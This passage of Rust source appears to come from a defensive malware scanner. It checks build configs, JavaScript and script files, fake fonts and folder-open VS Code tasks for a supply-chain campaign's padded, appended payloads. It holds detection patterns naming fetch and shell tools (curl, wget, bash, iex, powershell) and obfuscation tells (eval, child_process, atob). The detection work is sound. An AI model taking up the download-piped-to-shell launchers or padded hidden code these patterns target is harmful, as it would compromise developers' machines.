//! The filesystem checks.
//!
//! Two of them, the implant and the git configuration, have a half that reads
//! the machine rather than the disk. That half arrives as an optional
//! [`Host`]: `None` under `--fs-only`, and the check says what it did not read.
//!
//! Every message here is matched verbatim by the conformance corpus, which is
//! the specification both implementations answer to. Changing a string is a
//! behaviour change, and the corpus will say so.

use crate::host::Host;
use crate::host_checks::{self, sh_quote, ProcessCheck};
use crate::indicators::{Indicators, ManifestMatch};
use crate::manifest;
use crate::quarantine::{Apply, DryRun, Quarantine};
use crate::strip::{self, Plan};
use crate::verdict::{Finding, Kind, Verdict};
use crate::walk::Walk;
use std::fs;
use std::path::{Path, PathBuf};

/// Where confirmed artifacts go, if anywhere. The two variants are different
/// types, so a dry run has no way to move a file. See `quarantine`.
pub enum Sink<'a> {
    Dry(&'a Quarantine<DryRun>),
    Apply(&'a mut Quarantine<Apply>),
}

impl Sink<'_> {
    /// Where this run's quarantine is, or would be.
    pub fn root(&self) -> &Path {
        match self {
            Sink::Dry(q) => q.root(),
            Sink::Apply(q) => q.root(),
        }
    }

    /// Record a confirmed artifact. Returns the line to print under it.
    pub(crate) fn take(&mut self, path: &Path, reason: &str) -> String {
        match self {
            Sink::Dry(q) => q.would_take(path).line(),
            Sink::Apply(q) => match q.take(path, reason) {
                Ok(o) => o.line(),
                Err(e) => format!("QUARANTINE FAILED ({e}): {}", path.display()),
            },
        }
    }

    /// Cut a payload out of a file, keeping the original. Returns the line to
    /// print under the finding. A dry run has no way to do it: `strip` does
    /// not exist on `Quarantine<DryRun>`.
    fn strip(&mut self, path: &Path, plan: &Plan) -> String {
        let outcome = match self {
            Sink::Dry(q) => q.would_strip(path).line(),
            Sink::Apply(q) => match q.strip(path, &plan.keep, "stripped-config") {
                Ok(o) => o.line(),
                Err(e) => {
                    return format!(
                        "STRIP FAILED ({e}), the file is unchanged: {}",
                        path.display()
                    )
                }
            },
        };
        let verb = match self {
            Sink::Dry(_) => "would strip",
            Sink::Apply(_) => "stripped",
        };
        format!(
            "{verb} {} bytes appended after line {}\n{outcome}",
            plan.removed, plan.last_kept_line
        )
    }
}

/// The config filenames the campaign appends to.
pub(crate) fn is_build_config(name: &str) -> bool {
    const STEMS: &[&str] = &[
        "postcss.config",
        "tailwind.config",
        "eslint.config",
        "vite.config",
        "next.config",
        "rollup.config",
        "webpack.config",
        "babel.config",
        "gridsome.config",
        "vue.config",
    ];
    // A declaration file is never run, whatever it is named:
    // `tailwind.config.d.ts` is read as TypeScript source instead. ADR-0072.
    let declaration = name.to_ascii_lowercase().ends_with(".d.ts");
    name == "truffle.js"
        || !declaration
            && STEMS
                .iter()
                .any(|s| name.starts_with(s) && name[s.len()..].starts_with('.'))
}

/// JavaScript and TypeScript source. Read for confirmed indicators as well as
/// the build configs: the campaign appends the same payload, behind the same
/// padding, to route files, `App.js`, `jest.config.js` and others the config
/// names miss. ADR-0058.
pub(crate) fn is_js_source(name: &str) -> bool {
    const EXTENSIONS: &[&str] = &[".js", ".mjs", ".cjs", ".ts", ".jsx", ".tsx"];
    let lower = name.to_ascii_lowercase();
    EXTENSIONS.iter().any(|e| lower.ends_with(e))
}

/// Scripts other than JavaScript that the campaign plants or that run a
/// loader: Python (the `conftest.py` and `utils/` loader), Gradle (the
/// `startApi` launcher), shell, PowerShell and batch files, GitHub workflow
/// files, and files with no extension at all, such as the launcher's
/// `android/service` or the `init` a `package.json` hook runs. Read for
/// confirmed indicators from 4.0.0. ADR-0080.
pub(crate) fn is_script_source(path: &Path, name: &str) -> bool {
    const EXTENSIONS: &[&str] = &[
        ".py", ".gradle", ".kts", ".sh", ".bash", ".ps1", ".bat", ".cmd",
    ];
    let lower = name.to_ascii_lowercase();
    if EXTENSIONS.iter().any(|e| lower.ends_with(e)) || !name.contains('.') {
        return true;
    }
    let workflow = path
        .parent()
        .is_some_and(|d| d.ends_with(Path::new(".github/workflows")));
    workflow && (lower.ends_with(".yml") || lower.ends_with(".yaml"))
}

/// The largest script, or file read for weak signals, the folder check reads.
/// The git check uses the same bound so the two agree.
pub(crate) const SCRIPT_MAX: u64 = 1024 * 1024;

/// What the remedy says for a script carrying an indicator: it is never cut.
const SCRIPT_REMEDY: &str = "not stripped: the loader is the whole file and other files may import it. Delete the clone and re-clone after the remote is clean.";

/// How many blank characters in a row, before code on the same line, make a
/// line worth a look. Every padding the campaign is known to use is longer:
/// 131 tabs and more. ADR-0080.
pub(crate) const PADDING: usize = 80;

/// The first line where code follows a run of at least [`PADDING`] spaces or
/// tabs: its number, the length of the run, and what the run is made of.
pub(crate) fn padded_code(text: &str) -> Option<(usize, usize, &'static str)> {
    for (i, line) in text.lines().enumerate() {
        if line.len() <= PADDING {
            continue;
        }
        let (mut spaces, mut tabs) = (0usize, 0usize);
        for &c in line.as_bytes() {
            match c {
                b' ' => spaces += 1,
                b'\t' => tabs += 1,
                b'\r' => (spaces, tabs) = (0, 0),
                _ => {
                    if spaces + tabs >= PADDING {
                        let what = match (spaces, tabs) {
                            (_, 0) => "spaces",
                            (0, _) => "tabs",
                            _ => "blank characters",
                        };
                        return Some((i + 1, spaces + tabs, what));
                    }
                    (spaces, tabs) = (0, 0);
                }
            }
        }
    }
    None
}

/// A review line for a padded line, or nothing.
fn padding_review(path: &Path, text: &str) -> Option<Finding> {
    let (line, run, what) = padded_code(text)?;
    Some(
        Finding::review(format!(
            "code after {run} {what} on line {line}, verify by hand: {}",
            path.display()
        ))
        .at(path),
    )
}

/// Is this a Python file? The padding rule applies to it as to JavaScript.
fn is_python(name: &str) -> bool {
    name.to_ascii_lowercase().ends_with(".py")
}

/// What a folder-open task's command does that no project needs it to:
/// start `node` on a file that is not a script, such as a font, or pipe a
/// download into a shell. Confirmed whatever payload sits behind it.
/// ADR-0080.
#[derive(Debug, PartialEq, Eq)]
pub(crate) enum Launcher {
    NodeOnNonScript(String),
    PipeToShell,
}

pub(crate) fn launcher_shape(command: &str) -> Option<Launcher> {
    const SCRIPT: &[&str] = &["js", "mjs", "cjs", "ts", "mts", "cts", "jsx", "tsx"];
    let unquote = |t: &str| {
        t.trim_matches(|c| matches!(c, '"' | '\'' | '`' | ';' | '&' | '(' | ')' | ','))
            .to_string()
    };
    let base = |t: &str| {
        t.rsplit(['/', '\\'])
            .next()
            .unwrap_or(t)
            .to_ascii_lowercase()
    };
    let words: Vec<String> = command.split_whitespace().map(unquote).collect();
    if let Some(at) = words
        .iter()
        .position(|w| matches!(base(w).as_str(), "node" | "node.exe"))
    {
        for w in words.iter().skip(at + 1) {
            if matches!(w.as_str(), "-e" | "-p" | "--eval" | "--print" | "-i") {
                break;
            }
            if w.starts_with('-') || w.is_empty() {
                continue;
            }
            let file = base(w);
            if let Some((stem, ext)) = file.rsplit_once('.') {
                if !stem.is_empty() && !SCRIPT.contains(&ext) {
                    return Some(Launcher::NodeOnNonScript(crate::verdict::clean(w)));
                }
            }
            break;
        }
    }
    const FETCH: &[&str] = &[
        "curl",
        "wget",
        "iwr",
        "irm",
        "invoke-webrequest",
        "invoke-restmethod",
    ];
    const SHELL: &[&str] = &[
        "bash",
        "sh",
        "zsh",
        "dash",
        "ksh",
        "iex",
        "invoke-expression",
        "pwsh",
        "powershell",
        "python",
        "python3",
        "node",
    ];
    let segments: Vec<&str> = command.split('|').collect();
    for pair in segments.windows(2) {
        let (Some(left), Some(right)) = (pair.first(), pair.get(1)) else {
            continue;
        };
        let fetches = left
            .split_whitespace()
            .any(|w| FETCH.contains(&base(&unquote(w)).as_str()));
        let mut next = right.split_whitespace().map(|w| base(&unquote(w)));
        let mut first = next.next().unwrap_or_default();
        if first == "sudo" {
            first = next.next().unwrap_or_default();
        }
        if fetches && SHELL.contains(&first.as_str()) {
            return Some(Launcher::PipeToShell);
        }
    }
    None
}

/// The commands a tasks.json runs on folder open, read as VS Code reads it
/// (a file that does not parse is judged on its whole text), and the first
/// launcher shape among them. Shared with the git check so the two agree.
/// ADR-0080.
pub(crate) fn folder_open_shape(body: &str) -> (Vec<String>, Option<Launcher>) {
    let commands = crate::manifest::folder_open_commands(body).unwrap_or_else(|_| {
        vec![crate::unescape::decode(body).unwrap_or_else(|| body.to_string())]
    });
    let shape = commands.iter().find_map(|c| launcher_shape(c));
    (commands, shape)
}

/// Is this path detection tooling, judged relative to the root it was found
/// under, as the tooling patterns are written for a repository's own paths?
fn is_tooling(path: &Path, roots: &[PathBuf]) -> bool {
    let relative = roots
        .iter()
        .filter_map(|r| path.strip_prefix(r).ok())
        .min_by_key(|p| p.as_os_str().len())
        .unwrap_or(path);
    crate::remote::is_detection_tooling(&relative.to_string_lossy().replace('\\', "/"))
}

/// Obfuscation tells, used to qualify a "content after the module end"
/// finding. Without this a flat config that legitimately runs long is flagged.
fn looks_like_payload(tail: &str) -> bool {
    const TELLS: &[&str] = &[
        "eval(",
        "new Function(",
        "Buffer.from(",
        "child_process",
        "atob(",
        "fromCharCode",
    ];
    TELLS.iter().any(|t| tail.contains(t)) || tail.lines().any(|l| l.len() > 500)
}

/// A config whose module ends and is then followed by a long remainder that
/// looks like a payload. Returns the line count and the line the module ends
/// on. Shared by the machine check and the remote one, so the two cannot come
/// to disagree about what a suspicious config looks like.
pub(crate) fn payload_shaped_tail(body: &str) -> Option<(usize, usize)> {
    let lines: Vec<&str> = body.lines().collect();
    let total = lines.len();
    let end = lines
        .iter()
        .rposition(|l| l.starts_with("export default") || l.starts_with("module.exports"))?;
    if total <= end + 16 {
        return None;
    }
    let tail = lines.get(end + 1..).unwrap_or_default().join("\n");
    looks_like_payload(&tail).then_some((total, end + 1))
}

/// `.vscode/tasks.json`, the editor task that runs on folder open.
pub(crate) fn is_tasks_json(p: &Path) -> bool {
    p.file_name().and_then(|n| n.to_str()) == Some("tasks.json")
        && p.parent()
            .and_then(|d| d.file_name())
            .and_then(|n| n.to_str())
            == Some(".vscode")
}

/// The folder-open task check, one file at a time, so a scan can read each
/// `tasks.json` the moment the walk finds it. ADR-0059.
pub struct TasksJson {
    seen: usize,
    flagged: usize,
}

impl TasksJson {
    pub fn open(v: &mut Verdict) -> Self {
        v.section("Workspace tasks that run on folder open");
        Self {
            seen: 0,
            flagged: 0,
        }
    }

    pub fn inspect(&mut self, path: &Path, ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
        self.seen += 1;
        let Ok(bytes) = fs::read(path) else {
            return;
        };
        // A published campaign tasks.json is confirmed by what it is, even
        // where it carries no indicator string: ADR-0045.
        if let Some(label) = ind.known_file(&bytes) {
            self.flagged += 1;
            let line = sink.take(path, "malicious-tasks-json");
            v.push(
                Finding::hit(
                    Kind::TasksJson,
                    format!(
                        "tasks.json matches a known campaign file ({label}): {}",
                        path.display()
                    ),
                )
                .at(path)
                .with_remedy(line),
            );
            return;
        }
        let body = String::from_utf8_lossy(&bytes);
        if !crate::unescape::contains_decoded(&body, "folderOpen") {
            return;
        }
        self.flagged += 1;
        if ind.has_strong(&body) {
            let line = sink.take(path, "malicious-tasks-json");
            v.push(
                Finding::hit(
                    Kind::TasksJson,
                    format!(
                        "tasks.json runs on folder open AND contains an indicator: {}",
                        path.display()
                    ),
                )
                .at(path)
                .with_remedy(line),
            );
            return;
        }
        // Its shape, whatever payload sits behind it. Read as VS Code reads
        // it; a file that does not parse is judged on its whole text.
        let (commands, shape) = folder_open_shape(&body);
        if let Some(shape) = shape {
            let what = match shape {
                Launcher::NodeOnNonScript(file) => {
                    format!("starts node on a file that is not a script ({file})")
                }
                Launcher::PipeToShell => "pipes a download into a shell".to_string(),
            };
            let line = sink.take(path, "malicious-tasks-json");
            v.push(
                Finding::hit(
                    Kind::TasksJson,
                    format!(
                        "tasks.json runs on folder open and {what}: {}",
                        path.display()
                    ),
                )
                .at(path)
                .with_remedy(line),
            );
            return;
        }
        let shown = commands
            .iter()
            .filter(|c| !c.contains('\n') && !c.trim().is_empty())
            .map(|c| crate::verdict::clean(c.trim()))
            .collect::<Vec<_>>()
            .join("; ");
        let shown = if shown.chars().count() > 100 {
            format!("{}...", shown.chars().take(100).collect::<String>())
        } else {
            shown
        };
        let message = if shown.is_empty() {
            format!(
                "tasks.json runs on folder open, verify the command by hand: {}",
                path.display()
            )
        } else {
            format!(
                "tasks.json runs on folder open, verify the command by hand ({shown}): {}",
                path.display()
            )
        };
        v.push(Finding::review(message).at(path));
    }

    pub fn finish(self, v: &mut Verdict) {
        if self.flagged == 0 {
            v.push(Finding::ok(if self.seen == 0 {
                "no .vscode/tasks.json found under the scanned paths".to_string()
            } else {
                format!(
                    "{} .vscode/tasks.json checked, none run on folder open",
                    self.seen
                )
            }));
        }
    }
}

pub fn tasks_json(walk: &Walk, ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
    let mut check = TasksJson::open(v);
    for path in walk.files.iter().filter(|p| is_tasks_json(p)) {
        check.inspect(path, ind, v, sink);
    }
    check.finish(v);
}

/// What to do with a build config that carries an indicator.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OnInfectedConfig {
    /// `check`: report it and leave it. `--apply` moves files, and moving this
    /// one would take the project's own config with it.
    Report,
    /// `clean`: cut an appended payload out of the file, keeping the original.
    Strip,
}

const DO_NOT_EDIT: &str = "do not edit this file by hand. `polinrider clean` strips an appended payload and keeps the original; otherwise delete the clone and re-clone after the remote is clean.";

/// A hit in a file that strip may cut: report it, cut it, or say why not.
/// Returns whether it was cut.
fn infected_source(
    path: &Path,
    message: String,
    planned: Result<Plan, strip::Refusal>,
    on_infected: OnInfectedConfig,
    v: &mut Verdict,
    sink: &mut Sink,
) -> bool {
    let hit = Finding::hit(
        Kind::Config {
            strippable: planned.is_ok(),
        },
        message,
    )
    .at(path);
    match (on_infected, planned) {
        (OnInfectedConfig::Report, _) => {
            v.push(hit.with_remedy(DO_NOT_EDIT));
            false
        }
        (OnInfectedConfig::Strip, Ok(plan)) => {
            show_cut(&plan, v);
            v.push(hit.with_remedy(sink.strip(path, &plan)));
            true
        }
        (OnInfectedConfig::Strip, Err(refusal)) => {
            v.push(hit.with_remedy(format!(
                "not stripped: {}. Delete the clone and re-clone after the remote is clean.",
                refusal.reason()
            )));
            false
        }
    }
}

/// Said every time something was stripped, because it is the part people
/// assume the opposite of: the working tree is clean and the repository is
/// not.
fn strip_notes(v: &mut Verdict) {
    v.push(Finding::info(
        "Stripping cleans the files in the working tree. It does not touch git: the commit that carried the payload may still be in this repository's history and on its remote.",
    ));
    v.push(Finding::info(
        "Review each change with git diff before committing it. Nothing was staged, committed, reset or stashed.",
    ));
}

/// The build-config check, one file at a time. ADR-0059.
pub struct BuildConfigs {
    seen: usize,
    flagged: usize,
    stripped: usize,
    on_infected: OnInfectedConfig,
}

impl BuildConfigs {
    pub fn open(on_infected: OnInfectedConfig, v: &mut Verdict) -> Self {
        v.section("Build configs with code after the module end");
        Self {
            seen: 0,
            flagged: 0,
            stripped: 0,
            on_infected,
        }
    }

    pub fn inspect(&mut self, path: &Path, ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
        self.seen += 1;
        // Bytes, not a string: a payload does not promise to be valid UTF-8,
        // and a file that failed to decode used to be skipped without a word.
        let Ok(bytes) = fs::read(path) else {
            v.push(
                Finding::review(format!(
                    "could not read, so it was not checked: {}",
                    path.display()
                ))
                .at(path),
            );
            return;
        };
        let body = String::from_utf8_lossy(&bytes);

        if let Some(planned) = strip::plan(&bytes, ind) {
            self.flagged += 1;
            let message = format!("config file contains an indicator: {}", path.display());
            if infected_source(path, message, planned, self.on_infected, v, sink) {
                self.stripped += 1;
            }
            return;
        }

        // A whole file known from the campaign, with no indicator string to
        // cut at: confirmed, and not one strip will touch. ADR-0045.
        if let Some(label) = ind.known_file(&bytes) {
            self.flagged += 1;
            v.push(
                Finding::hit(
                    Kind::Config { strippable: false },
                    format!(
                        "config file matches a known campaign file ({label}): {}",
                        path.display()
                    ),
                )
                .at(path)
                .with_remedy(
                    "not stripped: the whole file is a known campaign file. Delete the clone and re-clone after the remote is clean.",
                ),
            );
            return;
        }

        if let Some((total, end)) = payload_shaped_tail(&body) {
            self.flagged += 1;
            v.push(
                Finding::review(format!(
                    "content after module end that looks like a payload ({total} lines, module ends at {end}): {}",
                    path.display()
                ))
                .at(path),
            );
        }

        // Nuxt writes its own configs into .nuxt and rewrites them on every
        // run, with config inlined on one line. The indicators, the known
        // hashes and the payload-shaped tail still apply there. ADR-0072.
        let generated = path.components().any(|c| c.as_os_str() == ".nuxt");
        // Code pushed off-screen by padding, as the TypeScript loader sits
        // in vite.config.ts and next.config.ts on a line far short of 4000.
        // ADR-0080.
        if !generated {
            if let Some(review) = padding_review(path, &body) {
                self.flagged += 1;
                v.push(review);
                return;
            }
        }
        if !generated && body.lines().any(|l| l.len() > 4000) {
            self.flagged += 1;
            v.push(
                Finding::review(format!(
                    "line longer than 4000 characters, an obfuscation tell: {}",
                    path.display()
                ))
                .at(path),
            );
        }
    }

    /// Close the section. Returns how many configs were stripped.
    pub fn finish(self, v: &mut Verdict) -> usize {
        if self.flagged == 0 {
            v.push(Finding::ok(format!(
                "{} build config files checked, nothing appended after the module end",
                self.seen
            )));
        }
        if self.stripped > 0 {
            strip_notes(v);
        }
        self.stripped
    }
}

/// Every build config in a walk. For tests and for a caller that has the
/// whole walk already.
pub fn build_configs(
    walk: &Walk,
    ind: &Indicators,
    on_infected: OnInfectedConfig,
    v: &mut Verdict,
    sink: &mut Sink,
) -> usize {
    let mut check = BuildConfigs::open(on_infected, v);
    for path in walk.by_name(is_build_config) {
        check.inspect(path, ind, v, sink);
    }
    check.finish(v)
}

/// The project files, each read once: every JavaScript and TypeScript file
/// for a confirmed indicator (ADR-0058), and every file under 1 MiB for the
/// weak signals (ADR-0047): not binary, the first string per file, matched as
/// written and not decoded, the operator's own detection files and
/// documentation set aside as the GitHub check sets them aside. One pass, so a file is read once however many
/// questions are asked of it, and one honest count of files read.
///
/// `configs_stripped` says whether the config check has already said what
/// stripping does and does not do.
pub struct ProjectFiles<'a> {
    pub roots: &'a [PathBuf],
    pub on_infected: OnInfectedConfig,
    pub configs_stripped: bool,
    /// Where a check that continues a stopped one picks the pass up.
    pub resume: Option<&'a crate::progress::Resume>,
    /// Where the pass leaves the sizes it learned, for step 3. `None` for a
    /// caller with no step 3 to hand them to.
    pub sizes: Option<&'a std::cell::RefCell<Sizes>>,
}

/// What the pass over the project files learned of each file's size, so that
/// step 3 does not ask for it again. Positions in `walk.files`, in order: the
/// files whose size is in the hash sweep's range, and the files the pass
/// never opened, whose size step 3 still has to ask for. Every other file was
/// opened and is outside the range.
#[derive(Debug, Default)]
pub struct Sizes {
    pub sweep: Vec<usize>,
    pub unknown: Vec<usize>,
}

/// The first 8 KB of an open file, and the rest only when those hold no NUL
/// byte: a binary file is read no further than it takes to say so. `None`
/// for a binary file or one that cannot be read.
fn read_text(file: &mut fs::File) -> Option<Vec<u8>> {
    use std::io::Read;
    let mut bytes = Vec::new();
    file.by_ref().take(8192).read_to_end(&mut bytes).ok()?;
    if bytes.contains(&0) {
        return None;
    }
    file.read_to_end(&mut bytes).ok()?;
    Some(bytes)
}

/// What the pass tells the scan as it goes.
pub enum Pass<'a> {
    /// How many files have been gone through, with the findings made since
    /// the last time: every thousand files or so and after each finding.
    Count(usize, Vec<Finding>),
    /// A save point: the `n`th file is `at`, every file before it is done,
    /// and these are the files the pass found something in so far. Every
    /// [`crate::progress::SAVE_EVERY`] files, after their findings were told.
    /// ADR-0060.
    Save {
        n: usize,
        at: &'a Path,
        found: &'a [PathBuf],
    },
}

/// Files are gone through in the walk's sorted order, so a position in the
/// pass is a path. A check that continues another skips every file before
/// its save point, except those that had a finding, which are read again.
pub fn project_files(
    walk: &Walk,
    files: &ProjectFiles,
    ind: &Indicators,
    v: &mut Verdict,
    sink: &mut Sink,
    tick: &mut dyn FnMut(Pass),
) -> crate::progress::Skipped {
    // A file another check already reported is not read again for a weak
    // signal. Sorted, so a home folder's worth of findings is a lookup.
    let mut reported: Vec<PathBuf> = v.findings().filter_map(|f| f.path.clone()).collect();
    reported.sort();
    let mut sources = Verdict::new();
    sources.section("JavaScript and TypeScript files carrying an indicator");
    let mut scripts = Verdict::new();
    scripts.section("Scripts carrying an indicator");
    let mut weak = Verdict::new();
    weak.section("Weak signals, which legitimate projects also contain");
    let (mut sources_read, mut weak_read, mut stripped) = (0usize, 0usize, 0usize);
    let (mut scripts_read, mut script_hits) = (0usize, 0usize);
    let mut source_hits = 0usize;
    let mut weak_hits = 0usize;
    let mut found: Vec<PathBuf> = Vec::new();
    let mut skipped = crate::progress::Skipped::default();
    let mut sizes = Sizes::default();

    for (n, path) in walk.files.iter().enumerate() {
        let before = sources.hits()
            + sources.reviews()
            + scripts.hits()
            + scripts.reviews()
            + weak.reviews();
        let save = n > 0 && n % crate::progress::SAVE_EVERY == 0;
        if n % 1024 == 0 || save {
            pass_tick(tick, n, &mut [&mut sources, &mut scripts, &mut weak]);
        }
        if save {
            tick(Pass::Save {
                n,
                at: path,
                found: &found,
            });
        }
        if let Some(resume) = files.resume {
            if *path < resume.from {
                if resume.reread.binary_search(path).is_ok() {
                    skipped.reread += 1;
                } else {
                    skipped.skipped += 1;
                    sizes.unknown.push(n);
                    continue;
                }
            }
        }
        let name = path.file_name().and_then(|x| x.to_str()).unwrap_or("");
        let tooling = is_tooling(path, files.roots);
        let as_source = is_js_source(name) && !is_build_config(name) && !tooling;
        let script_candidate =
            !as_source && !tooling && !is_js_source(name) && is_script_source(path, name);
        let weak_candidate = !ind.weak.is_empty()
            && !tooling
            && reported.binary_search(path).is_err()
            // Editor files: tasks.json has a stricter check of its own, and
            // folderOpen in settings.json is a known false positive the
            // corpus pins (settings-json-is-not-tasks-json).
            && !path.components().any(|c| c.as_os_str() == ".vscode");
        if !as_source && !script_candidate && !weak_candidate {
            sizes.unknown.push(n);
            continue;
        }
        // Opened once: the size comes from the open file, not from a second
        // look-up by path, and is kept for step 3.
        let Ok(mut file) = fs::File::open(path) else {
            sizes.unknown.push(n);
            continue;
        };
        let size = file.metadata().map(|m| m.len()).ok();
        match size {
            Some(len) if SWEEP.contains(&len) => sizes.sweep.push(n),
            Some(_) => {}
            None => sizes.unknown.push(n),
        }
        let small = size.is_some_and(|len| len <= SCRIPT_MAX);
        let as_weak = weak_candidate && small;
        let as_script = script_candidate && small;
        if !as_source && !as_script && !as_weak {
            continue;
        }
        let Some(bytes) = read_text(&mut file) else {
            continue;
        };
        drop(file);
        let text = String::from_utf8_lossy(&bytes);

        // The cheap question first, so a clean file is searched once.
        if as_source {
            sources_read += 1;
            if ind.has_strong(&text) {
                if let Some(planned) = strip::plan(&bytes, ind) {
                    source_hits += 1;
                    let message = format!("source file contains an indicator: {}", path.display());
                    if infected_source(
                        path,
                        message,
                        planned,
                        files.on_infected,
                        &mut sources,
                        sink,
                    ) {
                        stripped += 1;
                    }
                    // Reported here, so not again as a weak signal. Told
                    // now, and kept for a check that continues this one.
                    found.push(path.clone());
                    pass_tick(tick, n + 1, &mut [&mut sources, &mut scripts, &mut weak]);
                    continue;
                }
            }
            // The campaign's hiding place, whatever it hides. ADR-0080.
            if let Some(review) = padding_review(path, &text) {
                sources.push(review);
                found.push(path.clone());
                pass_tick(tick, n + 1, &mut [&mut sources, &mut scripts, &mut weak]);
                continue;
            }
        }
        if as_script {
            scripts_read += 1;
            if ind.has_strong(&text) {
                script_hits += 1;
                scripts.push(
                    Finding::hit(
                        Kind::Config { strippable: false },
                        format!("script file contains an indicator: {}", path.display()),
                    )
                    .at(path)
                    .with_remedy(SCRIPT_REMEDY),
                );
                found.push(path.clone());
                pass_tick(tick, n + 1, &mut [&mut sources, &mut scripts, &mut weak]);
                continue;
            }
            // Python and the extensionless file android/service is. ADR-0080.
            if is_python(name) || !name.contains('.') {
                if let Some(review) = padding_review(path, &text) {
                    scripts.push(review);
                    found.push(path.clone());
                    pass_tick(tick, n + 1, &mut [&mut sources, &mut scripts, &mut weak]);
                    continue;
                }
            }
        }
        if as_weak {
            weak_read += 1;
            if let Some(signal) = ind.weak.iter().find(|w| text.contains(w.as_str())) {
                weak_hits += 1;
                weak.push(
                    Finding::review(format!(
                        "mentions something the campaign also uses ({}), verify by hand: {}",
                        crate::verdict::clean(signal),
                        path.display()
                    ))
                    .at(path),
                );
            }
        }
        if sources.hits() + sources.reviews() + scripts.hits() + scripts.reviews() + weak.reviews()
            > before
        {
            found.push(path.clone());
            pass_tick(tick, n + 1, &mut [&mut sources, &mut scripts, &mut weak]);
        }
    }
    pass_tick(
        tick,
        walk.files.len(),
        &mut [&mut sources, &mut scripts, &mut weak],
    );
    if let Some(out) = files.sizes {
        *out.borrow_mut() = sizes;
    }
    if source_hits == 0 {
        sources.push(Finding::ok(format!(
            "{sources_read} JavaScript and TypeScript files read, none carries an indicator"
        )));
    }
    if script_hits == 0 {
        scripts.push(Finding::ok(format!(
            "{scripts_read} Python, Gradle, shell, workflow and other script files read, none carries an indicator"
        )));
    }
    if stripped > 0 && !files.configs_stripped {
        strip_notes(&mut sources);
    }
    if ind.weak.is_empty() {
        weak.push(Finding::ok("no weak indicators to look for"));
    } else if weak_hits == 0 {
        weak.push(Finding::ok(format!(
            "{weak_read} files read for weak signals, none matched"
        )));
    }
    // Anything found since the last tick is handed on with the sections.
    v.append(sources);
    v.append(scripts);
    v.append(weak);
    skipped
}

/// Hand the pass's new findings to the scan. The
/// findings stay in their own sections until the pass is done; only the
/// stream sees them early.
fn pass_tick(tick: &mut dyn FnMut(Pass), n: usize, sections: &mut [&mut Verdict]) {
    let mut fresh = Vec::new();
    for section in sections.iter_mut() {
        fresh.extend(section.take_fresh());
    }
    tick(Pass::Count(n, fresh))
}

/// The evidence for a cut, printed above the finding: the last line that
/// stays and the start of what goes. Shown in a dry run too, which is the
/// point of it. Nobody should have to take the cut on trust.
fn show_cut(plan: &Plan, v: &mut Verdict) {
    // The last line as it will be, not as it is: in the file as found, that
    // line still has the padding and the payload on the end of it.
    let kept = String::from_utf8_lossy(&plan.keep);
    v.detail(format!(
        "keeps through line {}: {}",
        plan.last_kept_line,
        kept.lines().last().unwrap_or_default()
    ));
    v.detail(format!(
        "cuts {} bytes, starting: {}",
        plan.removed, plan.preview
    ));
}

/// What a font file of each kind the font check reads really starts with.
/// Web fonts open `wOFF` or `wOF2`; TrueType and OpenType open with the
/// version number `00 01 00 00`, or `true`, `OTTO` or `typ1`. ADR-0065.
pub const TRUETYPE_MAGIC: &[&[u8]] = &[b"\x00\x01\x00\x00", b"true", b"OTTO", b"typ1"];

/// Is this a TrueType or OpenType font by its name, in lower case? The
/// October 2026 loaders moved from `.woff2` to `fa-solid-300.ttf`.
pub fn is_truetype_name(lower: &str) -> bool {
    lower.ends_with(".ttf") || lower.ends_with(".otf")
}

/// A TrueType or OpenType font larger than this is read for its first bytes
/// only, and not hashed: real ones run to tens of megabytes, and every
/// published fake font is under one. ADR-0065.
pub const TRUETYPE_HASH_MAX: u64 = 4 * 1024 * 1024;

pub fn fonts(walk: &Walk, ind: &Indicators, v: &mut Verdict, sink: &mut Sink) {
    v.section("Font files that are not fonts");
    let mut seen = 0usize;
    let mut flagged = 0usize;

    for path in walk.by_name(|n| {
        let lower = n.to_ascii_lowercase();
        (lower.ends_with(".woff") || lower.ends_with(".woff2") || is_truetype_name(&lower))
            && !n.starts_with("._")
    }) {
        if path.components().any(|c| c.as_os_str() == "__MACOSX") {
            continue;
        }
        seen += 1;
        let truetype = path
            .file_name()
            .and_then(|n| n.to_str())
            .is_some_and(|n| is_truetype_name(&n.to_ascii_lowercase()));
        let Ok(mut file) = fs::File::open(path) else {
            continue;
        };
        let large = truetype && file.metadata().is_ok_and(|m| m.len() > TRUETYPE_HASH_MAX);
        let bytes = if large {
            // Its first four bytes decide; too large to be a published fake.
            match first_bytes_of(&mut file) {
                Some(head) => head.to_vec(),
                None => continue,
            }
        } else {
            let mut bytes = Vec::new();
            if std::io::Read::read_to_end(&mut file, &mut bytes).is_err() {
                continue;
            }
            bytes
        };

        // A published fake font, by its hash: named, and caught even if it
        // ever starts with a font's magic bytes. ADR-0045.
        if let Some(label) = (!large).then(|| ind.known_file(&bytes)).flatten() {
            flagged += 1;
            let line = sink.take(path, "font-masquerade");
            v.push(
                Finding::hit(
                    Kind::FakeFont,
                    format!(
                        "font file matches a known campaign file ({label}): {}",
                        path.display()
                    ),
                )
                .at(path)
                .with_remedy(line),
            );
            continue;
        }

        // An empty file has no magic bytes to check, and a Git LFS pointer is
        // a text stub standing in for the font. Both are known false
        // positives, both pinned by conformance cases.
        if bytes.is_empty() || bytes.starts_with(b"version https://git-lfs") {
            continue;
        }
        let Some(magic) = bytes.get(..4) else {
            // Shorter than four bytes and not empty: not a font, but not worth
            // a confirmed hit either. The shell skips these too.
            continue;
        };
        let real = if truetype {
            TRUETYPE_MAGIC.contains(&magic)
        } else {
            magic == b"wOFF" || magic == b"wOF2" || magic == b"vers"
        };
        if real {
            continue;
        }

        flagged += 1;
        let hex = magic
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect::<Vec<_>>()
            .join(" ");
        let line = sink.take(path, "font-masquerade");
        v.push(
            Finding::hit(
                Kind::FakeFont,
                format!(
                    "font file is not a font (first bytes: {hex}): {}",
                    path.display()
                ),
            )
            .at(path)
            .with_remedy(line),
        );
    }

    if flagged == 0 {
        v.push(Finding::ok(format!(
            "{seen} font files checked, all are real fonts"
        )));
    }
}

/// Campaign packages a project installs, read out of its manifests and
/// lockfiles by name (ADR-0041), and hijacked releases of real packages, by
/// name and version (ADR-0063). A name inside a longer one, or in a
/// description, is not a dependency on it.
pub fn packages(walk: &Walk, ind: &Indicators, v: &mut Verdict) {
    v.section("Known-bad packages");
    let mut found = false;

    for path in walk.by_name(manifest::is_manifest) {
        let Ok(bytes) = fs::read(path) else {
